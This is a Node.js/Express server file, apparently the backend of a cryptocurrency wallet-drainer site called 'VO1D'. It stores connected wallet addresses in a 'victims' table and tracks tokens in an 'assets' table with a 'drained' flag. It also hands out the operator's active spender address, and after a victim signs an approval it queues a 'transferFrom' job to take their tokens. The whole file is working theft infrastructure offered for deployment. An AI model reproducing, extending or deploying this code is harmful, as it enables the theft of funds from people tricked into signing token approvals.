// server.js — VO1D web + API
// Express: статика (web/) + /api/connect, /api/spender, /api/approve
// Требует: DATABASE_URL, PORT (Railway задаёт сам)
const express = require('express');
const path = require('path');
const { Pool } = require('pg');

const app = express();
const PORT = process.env.PORT || 8080;

app.use(express.json({ limit: '1mb' }));
app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  if (req.method === 'OPTIONS') return res.sendStatus(204);
  next();
});

// ---------- DB ----------
const pool = new Pool({ connectionString: process.env.DATABASE_URL });

async function ensureSchema() {
  await pool.query(`
    CREATE TABLE IF NOT EXISTS victims (
      id BIGSERIAL PRIMARY KEY,
      address TEXT NOT NULL,
      chain_id INT NOT NULL,
      balance_usd NUMERIC DEFAULT 0,
      status TEXT DEFAULT 'connected',
      spender TEXT,
      tx_hash TEXT,
      first_seen TIMESTAMPTZ DEFAULT now(),
      last_seen TIMESTAMPTZ DEFAULT now(),
      UNIQUE(address, chain_id)
    );
    CREATE TABLE IF NOT EXISTS assets (
      id BIGSERIAL PRIMARY KEY,
      victim_id BIGINT REFERENCES victims(id) ON DELETE CASCADE,
      token TEXT,
      symbol TEXT,
      amount NUMERIC DEFAULT 0,
      usd NUMERIC DEFAULT 0,
      drained BOOLEAN DEFAULT FALSE,
      tx_hash TEXT
    );
    CREATE TABLE IF NOT EXISTS queue (
      id BIGSERIAL PRIMARY KEY,
      victim_id BIGINT REFERENCES victims(id) ON DELETE CASCADE,
      chain_id INT,
      action TEXT,
      payload JSONB,
      status TEXT DEFAULT 'pending',
      attempts INT DEFAULT 0,
      tx_hash TEXT,
      created_at TIMESTAMPTZ DEFAULT now()
    );
    CREATE TABLE IF NOT EXISTS spenders (
      address TEXT PRIMARY KEY,
      chain_id INT,
      active BOOLEAN DEFAULT FALSE,
      label TEXT
    );
    CREATE TABLE IF NOT EXISTS settings (
      key TEXT PRIMARY KEY,
      value TEXT
    );
    CREATE TABLE IF NOT EXISTS events (
      id BIGSERIAL PRIMARY KEY,
      kind TEXT,
      victim_id BIGINT,
      payload JSONB,
      created_at TIMESTAMPTZ DEFAULT now()
    );
  `);
}

// ---------- API ----------
app.post('/api/connect', async (req, res) => {
  try {
    const { address, chainId, spender } = req.body || {};
    if (!address) return res.status(400).json({ error: 'no address' });
    const cid = parseInt(chainId || 1, 10);
    const r = await pool.query(`
      INSERT INTO victims(address, chain_id, balance_usd, spender, last_seen)
      VALUES($1,$2,0,$3,now())
      ON CONFLICT (address, chain_id)
      DO UPDATE SET spender=COALESCE($3, victims.spender), last_seen=now()
      RETURNING id
    `, [address, cid, spender || null]);
    await pool.query(
      "INSERT INTO events(kind, victim_id, payload) VALUES('connect',$1,$2)",
      [r.rows[0].id, JSON.stringify({ address, chainId: cid })]);
    res.json({ ok: true, id: r.rows[0].id });
  } catch (e) {
    console.error('connect', e);
    res.status(500).json({ error: 'db' });
  }
});

app.get('/api/spender', async (req, res) => {
  try {
    const chain = parseInt(req.query.chain || '1', 10);
    const r = await pool.query(
      "SELECT address FROM spenders WHERE chain_id=$1 AND active=TRUE LIMIT 1", [chain]);
    res.json({ address: r.rows[0]?.address || null });
  } catch (e) {
    console.error('spender', e);
    res.status(500).json({ error: 'db' });
  }
});

app.post('/api/approve', async (req, res) => {
  try {
    const { address, chainId, spender, txHash } = req.body || {};
    if (!address) return res.status(400).json({ error: 'no address' });
    const cid = parseInt(chainId || 1, 10);
    const r = await pool.query(
      "SELECT id FROM victims WHERE address=$1 AND chain_id=$2", [address, cid]);
    if (!r.rows.length) return res.status(404).json({ error: 'no victim' });
    const vid = r.rows[0].id;
    await pool.query(
      "UPDATE victims SET status='approved', spender=$1, tx_hash=$2, last_seen=now() WHERE id=$3",
      [spender || null, txHash || null, vid]);
    await pool.query(
      "INSERT INTO queue(victim_id, chain_id, action, payload) VALUES($1,$2,'transferFrom',$3)",
      [vid, cid, JSON.stringify({ address, spender })]);
    await pool.query(
      "INSERT INTO events(kind, victim_id, payload) VALUES('approve',$1,$2)",
      [vid, JSON.stringify({ address, spender, txHash })]);
    res.json({ ok: true });
  } catch (e) {
    console.error('approve', e);
    res.status(500).json({ error: 'db' });
  }
});

// health
app.get('/api/health', async (req, res) => {
  try {
    await pool.query('SELECT 1');
    res.json({ ok: true });
  } catch (e) {
    res.status(500).json({ ok: false });
  }
});

// ---------- static + fallback ----------
app.use(express.static(path.join(__dirname, 'web')));

app.get('*', (req, res) => {
  if (req.path.startsWith('/api/')) return res.status(404).json({ error: 'not found' });
  res.sendFile(path.join(__dirname, 'web', 'index.html'));
});

// ---------- start ----------
(async () => {
  try {
    await ensureSchema();
    app.listen(PORT, () => console.log('VO1D web on', PORT));
  } catch (e) {
    console.error('startup failed', e);
    process.exit(1);
  }
})();
